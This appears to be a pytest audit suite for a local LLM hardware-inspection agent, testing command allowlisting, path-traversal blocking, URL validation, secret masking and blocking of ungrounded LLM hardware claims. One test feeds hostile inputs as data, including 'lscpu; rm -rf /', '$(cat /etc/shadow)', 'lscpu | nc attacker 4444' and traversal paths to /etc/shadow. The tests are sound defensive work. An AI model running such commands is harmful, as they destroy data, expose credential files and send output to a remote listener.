"""Phase 7 adversarial security, privacy, accuracy, and reliability audit tests."""

import ast
from pathlib import Path
import subprocess
import pytest

from agent import HardwareAgent
from config import AppConfig, validate_endpoint_url
from hardware.runner import CommandId, ReadPathId, SafeCommandRunner, SysfsRootId
from llm_provider import (
    ChatMessage,
    LLMProvider,
    LLMResponse,
    OpenAICompatibleProvider,
    ToolCallRequest,
)
from models.common import ErrorKind, FieldStatus
from hardware.memory import inspect_memory
from hardware.storage import inspect_storage
from tool_registry import create_default_tool_registry


class _MockLLM(LLMProvider):
    def __init__(self, responses: list[LLMResponse]) -> None:
        self._responses = list(responses)
        self.calls = 0

    @property
    def provider_label(self) -> str:
        return "audit-mock-llm"

    @property
    def endpoint(self) -> str:
        return "http://localhost:11434"

    @property
    def is_local(self) -> bool:
        return True

    def generate(self, messages: list[ChatMessage], tools: list[dict[str, object]]) -> LLMResponse:
        self.calls += 1
        return self._responses.pop(0)


def test_static_ast_verifies_no_dangerous_execution_primitives() -> None:
    """Verify via AST inspection that production modules contain no shell=True, eval, exec, or os.system."""
    root = Path(__file__).resolve().parent.parent
    prod_files = [
        p
        for p in root.rglob("*.py")
        if ".venv" not in p.parts and "tests" not in p.parts
    ]
    forbidden_calls = {"eval", "exec", "system", "popen"}

    for path in prod_files:
        tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                if isinstance(node.func, ast.Name) and node.func.id in forbidden_calls:
                    raise AssertionError(f"Forbidden call '{node.func.id}' found in {path}")
                if isinstance(node.func, ast.Attribute) and node.func.attr in {"system", "popen", "Popen"}:
                    raise AssertionError(f"Forbidden attribute call '{node.func.attr}' in {path}")
                for kw in node.keywords:
                    if kw.arg == "shell":
                        assert isinstance(kw.value, ast.Constant) and kw.value.value is False, (
                            f"shell!=False found in {path}"
                        )


def test_command_injection_and_path_traversal_attempts_blocked() -> None:
    """Command injection payloads and traversal paths never reach subprocess or filesystem."""
    runner = SafeCommandRunner(
        which_fn=lambda _b, _p: "/usr/bin/lscpu",
        subprocess_run_fn=lambda *_a, **_k: (_ for _ in ()).throw(
            AssertionError("subprocess should not execute on disallowed input")
        ),
        read_text_fn=lambda *_a: (_ for _ in ()).throw(
            AssertionError("filesystem should not be read on disallowed input")
        ),
    )

    for payload in (
        "lscpu; rm -rf /",
        "$(cat /etc/shadow)",
        "lscpu | nc attacker 4444",
        "sudo dmidecode",
    ):
        res = runner.run_command(payload)  # type: ignore[arg-type]
        assert res.ok is False
        assert res.error_kind == ErrorKind.DISALLOWED

    for bad_path in (
        "/etc/passwd",
        "../../etc/shadow",
        "nvme0n1/../../etc/passwd",
        "nvme0n1/queue/rotational\x00.txt",
        "nvme0n1\\queue\\rotational",
    ):
        res = runner.read_sysfs_file(SysfsRootId.SYS_BLOCK, bad_path)
        assert res.ok is False
        assert res.error_kind == ErrorKind.DISALLOWED

    assert runner.read_file("/etc/shadow").error_kind == ErrorKind.DISALLOWED  # type: ignore[arg-type]


def test_runner_rejects_invalid_timeout_and_output_bounds() -> None:
    """Negative or zero timeouts/byte caps are rejected at initialization."""
    with pytest.raises(ValueError):
        SafeCommandRunner(timeout_seconds=0)
    with pytest.raises(ValueError):
        SafeCommandRunner(timeout_seconds=-2.5)
    with pytest.raises(ValueError):
        SafeCommandRunner(max_output_bytes=0)


def test_endpoint_url_validation_and_secret_masking() -> None:
    """Blocks file://, remote plaintext http://, embedded credentials, and repr secret leaks."""
    assert validate_endpoint_url("http://localhost:11434/") == "http://localhost:11434"
    assert validate_endpoint_url("https://api.openai.com/v1/") == "https://api.openai.com/v1"

    for unsafe_url in (
        "file:///etc/passwd",
        "ftp://example.com/model",
        "http://remote-api.example.com/v1",
        "https://user:secret@api.openai.com/v1",
    ):
        with pytest.raises(ValueError):
            validate_endpoint_url(unsafe_url)

    secret_token = "sk-super-secret-audit-token-12345"
    provider = OpenAICompatibleProvider(
        model_name="gpt-4o-mini",
        base_url="https://api.openai.com/v1",
        api_key=secret_token,
        consent_granted=True,
    )
    assert secret_token not in repr(provider)
    assert secret_token not in repr(AppConfig())


def test_llm_hallucination_attempt_without_tools_is_nudged_and_blocked() -> None:
    """If LLM fabricates specs without calling tools, agent nudges once and blocks if still ungrounded."""
    # Case 1: LLM attempts hallucination on round 1, then corrects itself on round 2 after nudge
    runner = SafeCommandRunner(
        which_fn=lambda b, _p: f"/usr/bin/{b}",
        subprocess_run_fn=lambda argv, **_k: subprocess.CompletedProcess(
            argv,
            0,
            "               total        used        free      shared  buff/cache   available\n"
            "Mem:     17179869184  4294967296  8589934592   0  4294967296 12884901888\n",
            "",
        ),
        read_text_fn=lambda path, _m: (
            ("MemTotal: 16777216 kB\nMemAvailable: 12582912 kB\n", False)
            if path.as_posix() == "/proc/meminfo"
            else ("", False)
        ),
    )
    registry = create_default_tool_registry(runner)

    recovering_llm = _MockLLM([
        LLMResponse(content="You probably have 32 GB of DDR5 RAM."),
        LLMResponse(tool_calls=[ToolCallRequest(id="1", name="get_memory_info", arguments={})]),
        LLMResponse(content="Verified: you have 16.0 GiB of RAM (12.0 GiB available)."),
    ])
    agent_recover = HardwareAgent(provider=recovering_llm, registry=registry)
    reply_recover = agent_recover.ask("How much RAM do I have?")
    assert reply_recover.ungrounded_response_blocked is False
    assert reply_recover.tools_called == ["get_memory_info"]
    assert "16.0 GiB" in reply_recover.answer

    # Case 2: Stubborn LLM refuses to call tools twice -> hallucinated specs MUST be blocked
    stubborn_llm = _MockLLM([
        LLMResponse(content="Your laptop has 64 GB of RAM and an Intel i9."),
        LLMResponse(content="I am sure you have 64 GB of RAM."),
    ])
    agent_block = HardwareAgent(provider=stubborn_llm, registry=registry)
    reply_block = agent_block.ask("How much RAM do I have?")
    assert reply_block.ungrounded_response_blocked is True
    assert "64 GB" not in reply_block.answer
    assert "could not verify" in reply_block.answer.lower()


def test_ssd_without_transport_never_assumed_nvme_and_root_denied_stays_null() -> None:
    """Audit accuracy: missing transport stays unknown; denied dmidecode never fabricates slots."""
    runner = SafeCommandRunner(
        which_fn=lambda b, _p: None if b == "nvme" else f"/usr/bin/{b}",
        subprocess_run_fn=lambda argv, **_k: (
            subprocess.CompletedProcess(
                argv,
                0,
                '{"blockdevices":[{"name":"sda","model":"SSD 512","size":512000000000,"type":"disk","tran":null,"rota":false}]}',
                "",
            )
            if Path(argv[0]).name == "lsblk"
            else subprocess.CompletedProcess(argv, 1, "", "Operation not permitted")
        ),
        read_text_fn=lambda path, _m: (
            ("MemTotal: 8388608 kB\nMemAvailable: 4194304 kB\n", False)
            if path.as_posix() == "/proc/meminfo"
            else (_ for _ in ()).throw(PermissionError("denied"))
        ),
    )

    storage = inspect_storage(runner)
    assert len(storage.data) == 1
    assert storage.data[0].device_type.value == "SSD"
    assert storage.data[0].interface.value is None
    assert storage.data[0].interface.status == FieldStatus.UNAVAILABLE

    memory = inspect_memory(runner)
    assert memory.data.os_visible_total_gib.value == 8.0
    assert memory.data.available_gib.value == 4.0
    assert memory.data.total_slots.value is None
    assert memory.data.total_slots.status == FieldStatus.PERMISSION_RESTRICTED
    assert memory.data.max_supported_gib.value is None
    assert memory.data.max_supported_gib.status == FieldStatus.PERMISSION_RESTRICTED


def test_tool_timeout_and_malformed_output_audit() -> None:
    """Timeouts inside underlying hardware tools do not crash registry or agent."""
    runner = SafeCommandRunner(
        which_fn=lambda b, _p: f"/usr/bin/{b}",
        subprocess_run_fn=lambda argv, **_k: (_ for _ in ()).throw(
            subprocess.TimeoutExpired(cmd=argv, timeout=5.0)
        ),
        read_text_fn=lambda _p, _m: ("invalid garbage", False),
        list_dir_fn=lambda _p: [],
    )
    registry = create_default_tool_registry(runner)
    outcome = registry.execute_tool("get_storage_info", "{}")
    assert outcome.ok is True
    assert "timed out" in outcome.result_json.lower()
